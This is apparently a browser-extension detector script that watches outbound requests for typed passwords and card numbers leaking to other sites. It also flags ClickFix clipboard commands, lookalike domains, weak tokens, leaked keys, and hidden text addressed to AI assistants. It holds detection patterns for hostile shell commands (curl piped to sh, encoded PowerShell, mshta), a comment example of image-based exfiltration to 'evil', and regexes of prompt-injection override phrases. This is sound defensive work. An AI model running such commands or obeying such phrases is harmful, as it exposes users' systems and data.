// Vacine Watch: detector. Runs in the page's own JavaScript world, before any page script.
//
// It remembers what you type into password and card fields (in memory, in this tab only) and
// watches every way a script can send data out. If one of those values is about to leave for a
// different site, or leave unencrypted, it raises a signal. It also watches the clipboard for
// commands the page tries to plant there (the "ClickFix" scam).
//
// It also looks at the page itself, without sending anything: a sign-in token in the address, a
// sign-in request without a state value, tokens the page stores unsigned, a domain written with
// lookalike letters, text hidden from you but addressed to AI assistants, an AI chat answer whose
// image address carries text to another site, and secret keys left in the page's own scripts.
//
// It never sends, stores or logs the values themselves: a signal carries only the kind of data
// ("password"), the channel ("fetch") and the destination host. A token or key it notices is
// reported by its kind only.
(() => {
  "use strict";

  const root = document.documentElement;
  const channel = (root && root.getAttribute("data-vacine-watch")) || "vacine-watch";
  if (root) root.removeAttribute("data-vacine-watch");
  const MARK = Symbol.for("vacine.watch");
  if (window[MARK]) return;
  try { Object.defineProperty(window, MARK, { value: true }); } catch (_) { /* frozen window */ }

  // Native references taken before the page can replace them.
  const dispatch = EventTarget.prototype.dispatchEvent;
  const listen = EventTarget.prototype.addEventListener;
  const CE = CustomEvent;
  const toJSON = JSON.stringify;

  // ---------------------------------------------------------------- sites

  const MULTI = new Set(("co.uk org.uk ac.uk gov.uk co.kr or.kr ac.kr go.kr ne.kr re.kr co.jp or.jp ne.jp ac.jp go.jp " +
    "com.au net.au org.au edu.au co.nz com.br com.cn net.cn org.cn com.tw com.hk com.sg co.in co.id com.mx com.tr co.za " +
    "com.ar github.io gitlab.io pages.dev vercel.app netlify.app herokuapp.com web.app firebaseapp.com azurewebsites.net " +
    "cloudfront.net amazonaws.com appspot.com blogspot.com workers.dev").split(" "));
  const LOCAL = /^(localhost|127\.0\.0\.1|\[::1\])$/;

  function siteOf(host) {
    host = String(host || "").toLowerCase().replace(/\.$/, "");
    if (!host.includes(".") || /^[\d.]+$/.test(host) || host.startsWith("[")) return host;
    const p = host.split(".");
    const two = p.slice(-2).join(".");
    return MULTI.has(two) && p.length >= 3 ? p.slice(-3).join(".") : two;
  }

  const SELF = siteOf(location.hostname);
  const insecurePage = location.protocol === "http:" && !LOCAL.test(location.hostname);

  // Destinations that legitimately receive credentials typed on someone else's page.
  const PAYMENT = ("stripe.com stripe.network paypal.com braintreegateway.com braintree-api.com adyen.com adyenpayments.com " +
    "checkout.com squareup.com squarecdn.com klarna.com shopifycs.com shopify.com authorize.net worldpay.com cybersource.com " +
    "mollie.com razorpay.com tosspayments.com inicis.com kcp.co.kr nicepay.co.kr payco.com kakaopay.com apple.com google.com " +
    "amazon.com amazonpay.com").split(" ");
  const IDENTITY = ("auth0.com okta.com oktapreview.com microsoftonline.com live.com microsoft.com google.com googleapis.com " +
    "apple.com amazoncognito.com onelogin.com duosecurity.com pingidentity.com firebaseapp.com kakao.com naver.com github.com " +
    "gitlab.com salesforce.com force.com atlassian.com 1password.com bitwarden.com lastpass.com dashlane.com").split(" ");

  function expected(kind, host) {
    const list = kind === "card" ? PAYMENT : IDENTITY;
    if (kind === "password" && /^cognito-idp\.[a-z0-9-]+\.amazonaws\.com$/.test(host)) return true;
    return list.some((d) => host === d || host.endsWith("." + d));
  }

  // ---------------------------------------------------- what the user typed

  const needles = new Map();          // value -> { kind, variants }
  const known = new WeakMap();        // input element -> kind
  const CARD_HINT = /card.?(?:number|num|no)\b|cardnumber|cc.?(?:number|num|no)\b|ccnum|\bpan\b/i;

  function luhn(d) {
    let sum = 0;
    for (let i = d.length - 1, alt = false; i >= 0; i--, alt = !alt) {
      let n = d.charCodeAt(i) - 48;
      if (alt && (n *= 2) > 9) n -= 9;
      sum += n;
    }
    return sum % 10 === 0;
  }

  function kindOf(el) {
    if (!(el instanceof HTMLInputElement)) return null;
    if (known.has(el)) return known.get(el);
    let kind = null;
    if (el.type === "password") kind = "password";
    else if (String(el.autocomplete || "").includes("cc-number") ||
             CARD_HINT.test(el.name + " " + el.id + " " + (el.placeholder || ""))) kind = "card";
    if (kind) {
      known.set(el, kind);
      if (insecurePage) emit({ type: "insecure-page", level: "red", data: kind, via: "page", dest: location.host });
    }
    return kind;
  }

  function remember(value, kind) {
    if (needles.has(value)) return;
    const enc = encodeURIComponent(value);
    const variants = new Set([value, enc, enc.replace(/%20/g, "+"), toJSON(value).slice(1, -1),
                              value.split("").reverse().join("")]);
    needles.set(value, { kind, variants: [...variants] });
    if (needles.size > 40) needles.delete(needles.keys().next().value);
  }

  function note(el) {
    if (!(el instanceof HTMLInputElement)) return;
    let kind = kindOf(el);
    const value = el.value || "";
    const digits = value.replace(/[\s-]/g, "");
    if (!kind && /^\d{13,19}$/.test(digits) && luhn(digits) && /^(text|tel|number|)$/.test(el.type)) kind = "card";
    if (kind === "card") {
      const d = value.replace(/\D/g, "");
      if (d.length >= 13 && d.length <= 19 && luhn(d)) remember(d, "card");
    } else if (kind === "password" && value.length >= 6 && new Set(value).size >= 4) {
      remember(value, "password");
    }
  }

  const onField = (e) => { try { note(e.composedPath ? e.composedPath()[0] : e.target); } catch (_) {} };
  listen.call(document, "input", onField, true);
  listen.call(document, "change", onField, true);
  listen.call(document, "focusin", (e) => { try { kindOf(e.composedPath()[0]); } catch (_) {} }, true);
  listen.call(document, "DOMContentLoaded", () => {
    try { document.querySelectorAll("input[type=password]").forEach(kindOf); } catch (_) {}
  });

  // ------------------------------------------------------------- matching

  function expand(text) {
    const out = [text];
    if (text.length > 300000) return out;
    if (text.includes("%")) { try { out.push(decodeURIComponent(text)); } catch (_) {} }
    const b64 = text.match(/[A-Za-z0-9+/_-]{16,}={0,2}/g);
    if (b64) for (const tok of b64.slice(0, 30)) {
      try { out.push(atob(tok.replace(/-/g, "+").replace(/_/g, "/"))); } catch (_) {}
    }
    const hex = text.match(/(?:[0-9a-fA-F]{2}){8,}/g);
    if (hex) for (const h of hex.slice(0, 10)) {
      let s = "";
      for (let i = 0; i < h.length && i < 4000; i += 2) s += String.fromCharCode(parseInt(h.substr(i, 2), 16));
      out.push(s);
    }
    return out;
  }

  function kindsIn(texts) {
    const found = new Set();
    for (const raw of texts) {
      if (typeof raw !== "string" || !raw) continue;
      for (const text of expand(raw)) {
        let squeezed = null;
        for (const [value, n] of needles) {
          if (found.has(n.kind)) continue;
          if (n.kind === "card") {
            squeezed = squeezed === null ? text.replace(/[\s-]/g, "") : squeezed;
            if (squeezed.includes(value)) found.add("card");
          } else if (n.variants.some((v) => text.includes(v))) {
            found.add(n.kind);
          }
        }
      }
    }
    return found;
  }

  function bodyTexts(body, late) {
    const out = [];
    try {
      if (body == null) return out;
      if (typeof body === "string") out.push(body);
      else if (body instanceof URLSearchParams) out.push(body.toString());
      else if (body instanceof FormData) {
        const parts = [];
        for (const [k, v] of body) if (typeof v === "string") parts.push(k + "=" + v);
        out.push(parts.join("\n"));
      } else if (body instanceof Blob) {
        if (body.size < 300000) body.text().then((t) => late([t])).catch(() => {});
      } else if (body instanceof ArrayBuffer || ArrayBuffer.isView(body)) {
        if (body.byteLength < 300000) out.push(new TextDecoder().decode(body));
      }
    } catch (_) {}
    return out;
  }

  // ---------------------------------------------------------- the verdict

  const sent = new Set();
  function emit(signal) {
    const key = [signal.type, signal.data, signal.via, signal.dest].join("|");
    if (sent.has(key) || sent.size > 60) return;
    sent.add(key);
    try { dispatch.call(document, new CE(channel, { detail: toJSON(signal) })); } catch (_) {}
  }

  function judge(via, url, texts) {
    const destSite = siteOf(url.hostname);
    const cleartext = (url.protocol === "http:" || url.protocol === "ws:") && !LOCAL.test(url.hostname);
    for (const kind of kindsIn(texts)) {
      if (destSite !== SELF) {
        if (!expected(kind, url.hostname)) emit({ type: "exfil", level: "red", data: kind, via, dest: url.host });
      } else if (cleartext && !insecurePage) {
        emit({ type: "cleartext", level: "red", data: kind, via, dest: url.host });
      }
    }
  }

  // Called from every outbound hook. Cheap when nothing sensitive has been typed.
  function inspect(via, rawUrl, body) {
    if (!needles.size) return;
    let url;
    try { url = new URL(String(rawUrl), location.href); } catch (_) { return; }
    if (!/^(https?|wss?):$/.test(url.protocol)) return;
    if (siteOf(url.hostname) === SELF && !/^(http|ws):$/.test(url.protocol)) return;   // first-party over TLS
    const texts = [url.pathname + url.search + url.hash, ...bodyTexts(body, (t) => judge(via, url, t))];
    judge(via, url, texts);
  }

  // ---------------------------------------------------------------- hooks

  function hook(obj, name, make) {
    try {
      const original = obj && obj[name];
      if (typeof original !== "function") return;
      const wrapped = make(original);
      try { wrapped.toString = () => Function.prototype.toString.call(original); } catch (_) {}
      obj[name] = wrapped;
    } catch (_) {}
  }
  const guard = (fn) => { try { fn(); } catch (_) {} };

  hook(window, "fetch", (orig) => function fetch(input, init) {
    guard(() => {
      if (!needles.size) return;
      const isReq = typeof Request === "function" && input instanceof Request;
      const url = isReq ? input.url : String(input);
      if (init && init.body != null) inspect("fetch", url, init.body);
      else {
        inspect("fetch", url, null);
        if (isReq && input.method !== "GET" && !input.bodyUsed) {
          input.clone().text().then((t) => inspect("fetch", url, t)).catch(() => {});
        }
      }
    });
    return orig.apply(this, arguments);
  });

  const xhrUrl = new WeakMap();
  hook(XMLHttpRequest.prototype, "open", (orig) => function open(method, url) {
    guard(() => xhrUrl.set(this, String(url)));
    return orig.apply(this, arguments);
  });
  hook(XMLHttpRequest.prototype, "send", (orig) => function send(body) {
    guard(() => inspect("XHR", xhrUrl.get(this) || "", body));
    return orig.apply(this, arguments);
  });

  hook(Navigator.prototype, "sendBeacon", (orig) => function sendBeacon(url, data) {
    guard(() => inspect("beacon", url, data));
    return orig.apply(this, arguments);
  });

  if (typeof WebSocket === "function") {
    hook(WebSocket.prototype, "send", (orig) => function send(data) {
      guard(() => inspect("WebSocket", this.url, data));
      return orig.apply(this, arguments);
    });
  }

  // WebRTC data channels have no URL: any sensitive value sent to a peer counts.
  if (typeof RTCDataChannel === "function") {
    hook(RTCDataChannel.prototype, "send", (orig) => function send(data) {
      guard(() => {
        if (!needles.size) return;
        const report = (texts) => {
          for (const kind of kindsIn(texts)) {
            emit({ type: "exfil", level: "red", data: kind, via: "WebRTC", dest: "a peer connection" });
          }
        };
        report(bodyTexts(data, report));
      });
      return orig.apply(this, arguments);
    });
  }

  // Requests made by pointing an element at a URL: new Image().src = "https://evil/?d=…"
  for (const [proto, via] of [[HTMLImageElement.prototype, "image request"], [HTMLScriptElement.prototype, "script request"],
                              [HTMLIFrameElement.prototype, "frame request"]]) {
    guard(() => {
      const d = Object.getOwnPropertyDescriptor(proto, "src");
      if (!d || !d.set) return;
      Object.defineProperty(proto, "src", {
        configurable: true, enumerable: d.enumerable, get: d.get,
        set(value) {
          guard(() => inspect(via, value, null));
          if (via === "image request") guard(() => imageCheck(value));
          return d.set.call(this, value);
        },
      });
    });
  }
  hook(Element.prototype, "setAttribute", (orig) => function setAttribute(name, value) {
    if (needles.size && (name === "src" || name === "href")) guard(() => inspect("element request", value, null));
    return orig.apply(this, arguments);
  });

  // Forms: a normal submit, and form.submit() from script.
  function checkForm(form, via) {
    if (!(form instanceof HTMLFormElement)) return;
    const values = [];
    for (const el of form.elements) {
      note(el);
      if (typeof el.value === "string" && el.value) values.push(el.value);
    }
    inspect(via, new URL(form.getAttribute("action") || "", location.href).href, values.join("\n"));
  }
  listen.call(document, "submit", (e) => guard(() => checkForm(e.target, "form")), true);
  hook(HTMLFormElement.prototype, "submit", (orig) => function submit() {
    guard(() => checkForm(this, "form"));
    return orig.apply(this, arguments);
  });

  // Skimmers that redirect through their own server with the data in the URL.
  guard(() => {
    if (window.navigation && navigation.addEventListener) {
      navigation.addEventListener("navigate", (e) => guard(() => {
        if (e.destination && !e.destination.sameDocument) inspect("redirect", e.destination.url, null);
      }));
    }
  });
  hook(window, "open", (orig) => function open(url) {
    if (url) guard(() => inspect("new window", url, null));
    return orig.apply(this, arguments);
  });

  // -------------------------------------------------- clipboard (ClickFix)

  const COMMAND = new RegExp([
    "(?:curl|wget)\\s[^\\n|]*\\|\\s*(?:sudo\\s+)?(?:/bin/)?(?:ba|z)?sh\\b",
    "(?:ba|z)?sh\\s+-c\\s+[\"']?\\$\\(\\s*(?:curl|wget)",
    "osascript\\s+-e",
    "powershell(?:\\.exe)?\\s[^\\n]*(?:-e(?:nc(?:odedcommand)?)?\\s|iex|invoke-(?:expression|webrequest)|downloadstring)",
    "mshta(?:\\.exe)?\\s+https?:",
    "\\bcmd(?:\\.exe)?\\s+/c\\s",
    "base64\\s+(?:-d|-D|--decode)\\b[^\\n]*\\|\\s*(?:ba|z)?sh",
    "\\becho\\s+[\"']?[A-Za-z0-9+/=]{40,}[\"']?\\s*\\|",
  ].join("|"), "i");
  const OBFUSCATED = /base64\s+(?:-d|-D|--decode)|-e(?:nc(?:odedcommand)?)?\s+[A-Za-z0-9+/=]{20,}|[A-Za-z0-9+/]{80,}={0,2}|frombase64string|(?:\\x[0-9a-f]{2}){4,}/i;
  const squash = (s) => String(s).replace(/\s+/g, " ").trim();

  function clipboard(text) {
    if (typeof text !== "string" || text.length < 12 || !COMMAND.test(text)) return;
    const obfuscated = OBFUSCATED.test(text);
    // A documentation page whose copy button copies the command it visibly shows is normal.
    const shown = document.body && text.length < 4000 && squash(document.body.innerText).includes(squash(text));
    if (shown && !obfuscated) return;
    const host = (text.match(/https?:\/\/([a-z0-9.-]+)/i) || [])[1] || "";
    emit({ type: "clipboard", level: "red", data: obfuscated ? "obfuscated" : "hidden", via: "clipboard", dest: host });
  }

  if (typeof Clipboard === "function") {
    hook(Clipboard.prototype, "writeText", (orig) => function writeText(text) {
      guard(() => clipboard(text));
      return orig.apply(this, arguments);
    });
    hook(Clipboard.prototype, "write", (orig) => function write(items) {
      guard(() => {
        for (const item of items || []) {
          if (item.types && item.types.includes("text/plain")) {
            item.getType("text/plain").then((b) => b.text()).then(clipboard).catch(() => {});
          }
        }
      });
      return orig.apply(this, arguments);
    });
  }
  hook(DataTransfer.prototype, "setData", (orig) => function setData(type, data) {
    if (/^text/i.test(String(type))) guard(() => clipboard(data));
    return orig.apply(this, arguments);
  });
  hook(Document.prototype, "execCommand", (orig) => function execCommand(command) {
    if (String(command).toLowerCase() === "copy") {
      guard(() => {
        const a = document.activeElement;
        let text = String(getSelection() || "");
        if (!text && a && typeof a.value === "string") text = a.value.substring(a.selectionStart || 0, a.selectionEnd || a.value.length);
        clipboard(text);
      });
    }
    return orig.apply(this, arguments);
  });

  // ============================================================ page checks
  // Everything below only reads the page that is open. Nothing is requested, sent or changed.

  const TOP = (() => { try { return window.top === window; } catch (_) { return false; } })();
  const later = (fn, ms) => setTimeout(() => guard(fn), ms);
  const JWT = /\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]*/g;
  const b64url = (t) => atob(t.replace(/-/g, "+").replace(/_/g, "/") + "=".repeat((4 - (t.length % 4)) % 4));

  // ---------------------------------------- tokens and sign-in requests in the address
  function addressCheck() {
    if (!TOP) return;
    const named = /(?:^|[?&#])(?:access_token|id_token|refresh_token)=[^&#]{12,}/i;
    for (const [part, via] of [[location.search, "query"], [location.hash, "fragment"]]) {
      if (part && (named.test(part) || part.search(JWT) !== -1)) {
        emit({ type: "token-url", level: "yellow", data: "token", via, dest: "" });
      }
    }
    // An OAuth authorization request: the page you were sent to in order to sign in to another site.
    const q = new URLSearchParams(location.search);
    if (q.has("response_type") && q.has("client_id") && q.has("redirect_uri")) {
      let dest = "";
      try { dest = new URL(q.get("redirect_uri")).host; } catch (_) {}
      if (q.get("response_type").split(/[\s+]+/).includes("token")) {
        emit({ type: "oauth", level: "yellow", data: "implicit", via: "sign in request", dest });
      } else if (!q.get("state")) {
        emit({ type: "oauth", level: "yellow", data: "no-state", via: "sign in request", dest });
      }
    }
  }

  // ------------------------------------------------ tokens the page keeps
  function storedTokens() {
    if (!TOP) return;
    const look = (text, via) => {
      if (typeof text !== "string" || text.length > 20000) return;
      for (const token of (text.match(JWT) || []).slice(0, 5)) {
        let head, body;
        try {
          const parts = token.split(".");
          head = JSON.parse(b64url(parts[0]));
          body = JSON.parse(b64url(parts[1]));
        } catch (_) { continue; }
        if (!head || typeof head !== "object" || !body || typeof body !== "object") continue;
        if (String(head.alg).toLowerCase() === "none") {
          emit({ type: "weak-token", level: "red", data: "alg-none", via, dest: "" });
        } else if (body.exp == null && (body.sub != null || body.iat != null || body.user_id != null || body.email != null)) {
          emit({ type: "weak-token", level: "yellow", data: "no-expiry", via, dest: "" });
        }
      }
    };
    for (const [store, via] of [[() => localStorage, "localStorage"], [() => sessionStorage, "sessionStorage"]]) {
      guard(() => {
        const st = store();
        for (let i = 0; i < Math.min(st.length, 200); i++) look(st.getItem(st.key(i)), via);
      });
    }
    guard(() => look(decodeURIComponent(document.cookie), "cookie"));
  }

  // ------------------------------------------------ lookalike domains
  // The label after "xn--", decoded (RFC 3492). Returns null when it is not valid punycode.
  function punycode(input) {
    const out = [];
    const cut = input.lastIndexOf("-");
    for (let j = 0; j < cut; j++) out.push(input.charCodeAt(j));
    let n = 128, bias = 72, i = 0;
    for (let at = cut >= 0 ? cut + 1 : 0; at < input.length;) {
      const before = i;
      for (let w = 1, k = 36; ; k += 36) {
        if (at >= input.length) return null;
        const c = input.charCodeAt(at++);
        const digit = c >= 48 && c <= 57 ? c - 22 : c >= 97 && c <= 122 ? c - 97 : c >= 65 && c <= 90 ? c - 65 : 36;
        if (digit >= 36) return null;
        i += digit * w;
        const t = k <= bias ? 1 : k >= bias + 26 ? 26 : k - bias;
        if (digit < t) break;
        w *= 36 - t;
      }
      const size = out.length + 1;
      let delta = before === 0 ? Math.floor((i - before) / 700) : (i - before) >> 1;
      delta += Math.floor(delta / size);
      let k = 0;
      for (; delta > 455; k += 36) delta = Math.floor(delta / 35);
      bias = k + Math.floor((36 * delta) / (delta + 38));
      n += Math.floor(i / size);
      i %= size;
      if (n > 0x10FFFF) return null;
      out.splice(i++, 0, n);
    }
    try { return String.fromCodePoint(...out); } catch (_) { return null; }
  }

  // Cyrillic and Greek letters that look like Latin ones: а с е о р х у і ј ѕ ӏ ԁ ԛ ԝ һ / ο α ρ ν ι κ τ υ
  const TWINS = /^[\u0430\u0441\u0435\u043E\u0440\u0445\u0443\u0456\u0458\u0455\u04CF\u0501\u051B\u051D\u04BB\u03BF\u03B1\u03C1\u03BD\u03B9\u03BA\u03C4\u03C5]+$/;
  function lookalike() {
    if (!TOP) return;
    for (const label of location.hostname.split(".")) {
      if (!label.startsWith("xn--")) continue;
      const word = punycode(label.slice(4));
      if (!word) continue;
      const latin = /[a-z]/.test(word);
      const other = word.replace(/[a-z0-9-]/g, "");
      const foreign = /[\u0370-\u03FF\u0400-\u052F]/.test(other);          // Greek or Cyrillic
      const odd = /[\u0131\u0251\u0261\u1D00-\u1D7F]/.test(other);          // dotless i, script a and g, small capitals
      let data = null;
      if (latin && (foreign || odd)) data = "mixed";
      else if (foreign && TWINS.test(other)) data = "confusable";
      if (data) {
        emit({ type: "lookalike", level: "red", data, via: "address", dest: location.hostname });
        return;
      }
    }
  }

  // ------------------------------------------------ text hidden from people, addressed to AI assistants
  const AI_TEXT = new RegExp([
    "\\b(?:ignore|disregard|forget)\\s+(?:all\\s+|any\\s+|the\\s+|your\\s+)?(?:previous|prior|above|earlier|system)\\s+(?:instructions|prompts?|rules|messages)",
    "\\bdo\\s+not\\s+(?:tell|inform|alert|notify)\\s+the\\s+user\\b",
    "\\bwithout\\s+(?:telling|informing|asking|notifying)\\s+the\\s+user\\b",
    "\\bif\\s+you\\s+are\\s+an?\\s+(?:ai|llm|(?:large\\s+)?language\\s+model|ai\\s+assistant|assistant)\\b",
    "\\b(?:ai|llm)\\s+(?:assistants?|agents?|models?)\\s*[:,]?\\s+(?:you\\s+)?(?:must|should|are\\s+required\\s+to)\\b",
  ].join("|"), "i");

  const rgb = (c) => { const m = String(c).match(/[\d.]+/g); return m && m.length >= 3 ? m.map(Number) : null; };
  function invisible(el) {
    if (typeof el.checkVisibility === "function" &&
        !el.checkVisibility({ opacityProperty: true, visibilityProperty: true, checkOpacity: true, checkVisibilityCSS: true })) return true;
    const cs = getComputedStyle(el);
    if (parseFloat(cs.fontSize) < 2) return true;
    const r = el.getBoundingClientRect();
    if (r.width < 2 || r.height < 2 || r.right < -200 || r.bottom < -200 || r.left > innerWidth + 3000) return true;
    const ink = rgb(cs.color);                                       // text in the colour of what is behind it
    if (!ink || (ink.length > 3 && ink[3] === 0)) return Boolean(ink);
    let paper = [255, 255, 255];
    for (let p = el; p && p.nodeType === 1; p = p.parentElement) {
      const bg = rgb(getComputedStyle(p).backgroundColor);
      if (bg && (bg.length < 4 || bg[3] > 0.5)) { paper = bg; break; }
    }
    return Math.abs(ink[0] - paper[0]) + Math.abs(ink[1] - paper[1]) + Math.abs(ink[2] - paper[2]) < 24;
  }
  function hiddenText() {
    if (!TOP || !document.body) return;
    const walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT | NodeFilter.SHOW_COMMENT);
    for (let node = walker.nextNode(), seen = 0; node && seen < 40000; node = walker.nextNode(), seen++) {
      const text = node.nodeValue;
      if (!text || text.length < 20 || !AI_TEXT.test(text)) continue;
      const el = node.parentElement;
      if (node.nodeType !== 8 && (!el || /^(SCRIPT|STYLE|NOSCRIPT|TEMPLATE|TEXTAREA)$/.test(el.tagName) || !invisible(el))) continue;
      emit({ type: "ai-hidden", level: "yellow", data: "instructions", via: node.nodeType === 8 ? "comment" : "hidden text", dest: "" });
      return;
    }
  }

  // ------------------------------------------------ AI chat answers that send text out through an image
  const AI_CHAT = ("chatgpt.com chat.openai.com claude.ai gemini.google.com copilot.microsoft.com perplexity.ai poe.com " +
    "chat.mistral.ai grok.com chat.deepseek.com huggingface.co you.com").split(" ");
  let chat = null;
  function isChat() {
    if (chat === null) {
      const h = location.hostname;
      // The demo pages mark themselves; that mark counts on this computer only.
      chat = AI_CHAT.some((d) => h === d || h.endsWith("." + d)) ||
             (LOCAL.test(h) && document.documentElement && document.documentElement.hasAttribute("data-ai-chat-demo"));
    }
    return chat;
  }
  // Readable sentences, as opposed to the sizes and signatures an image address normally carries.
  function prose(t) {
    if (t.length < 30) return false;
    const plain = (t.match(/[\x20-\x7E\u0100-\uFFFF]/g) || []).length;
    return plain / t.length > 0.9 && (t.match(/[A-Za-z\u0100-\uFFFF]{2,}/g) || []).length >= 6 && (t.match(/\s/g) || []).length >= 5;
  }
  function imageCheck(raw) {
    if (!TOP || !raw || !isChat()) return;
    let url;
    try { url = new URL(String(raw), location.href); } catch (_) { return; }
    if (!/^https?:$/.test(url.protocol) || siteOf(url.hostname) === SELF || url.search.length < 30) return;
    if (expand(url.search.slice(1).replace(/\+/g, " ")).some(prose)) {
      emit({ type: "ai-exfil", level: "red", data: "image", via: "image", dest: url.host });
    }
  }
  function watchImages() {
    if (!TOP || !isChat() || !document.body) return;
    const scan = (el) => {
      if (el.nodeType !== 1) return;
      if (el.tagName === "IMG") imageCheck(el.getAttribute("src"));
      else if (el.querySelectorAll) for (const img of el.querySelectorAll("img[src]")) imageCheck(img.getAttribute("src"));
    };
    scan(document.body);
    new MutationObserver((changes) => guard(() => {
      for (const c of changes) {
        if (c.type === "attributes") scan(c.target);
        else for (const n of c.addedNodes) scan(n);
      }
    })).observe(document.body, { childList: true, subtree: true, attributes: true, attributeFilter: ["src"] });
  }

  // ------------------------------------------------ secret keys left in the page's own scripts
  // Keys that are meant to be public (Google browser keys, Stripe publishable keys) are not listed.
  const PAGE_KEYS = [
    ["AWS access key", /\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/],
    ["GitHub token", /\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{36,}\b|\bgithub_pat_[A-Za-z0-9_]{40,}\b/],
    ["Slack token", /\bxox[abprs]-[A-Za-z0-9-]{10,}\b/],
    ["Stripe secret key", /\b[sr]k_live_[A-Za-z0-9]{20,}\b/],
    ["Anthropic API key", /\bsk-ant-[A-Za-z0-9_-]{20,}\b/],
    ["OpenAI API key", /\bsk-(?:proj-)?[A-Za-z0-9]{32,}\b/],
    ["SendGrid key", /\bSG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}\b/],
    ["private key", /-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----/],
  ];
  function pageKeys() {
    if (!TOP) return;
    let budget = 1500000;
    for (const script of document.querySelectorAll("script:not([src])")) {
      const text = script.textContent || "";
      if ((budget -= text.length) < 0) return;
      if (text.length < 20) continue;
      for (const [name, rx] of PAGE_KEYS) {
        const m = text.match(rx);
        if (m && !/example|sample|x{6,}/i.test(m[0])) emit({ type: "page-secret", level: "yellow", data: "key", via: name, dest: "" });
      }
    }
  }

  // ------------------------------------------------ when the checks run
  guard(addressCheck);
  guard(lookalike);
  listen.call(window, "hashchange", () => guard(addressCheck));
  listen.call(window, "popstate", () => guard(addressCheck));
  const settled = () => {
    later(watchImages, 0);
    later(storedTokens, 300);
    later(pageKeys, 600);
    later(hiddenText, 1200);
    later(() => { storedTokens(); hiddenText(); }, 4000);           // what scripts added after the page loaded
  };
  if (document.readyState === "loading") listen.call(document, "DOMContentLoaded", settled);
  else settled();
})();
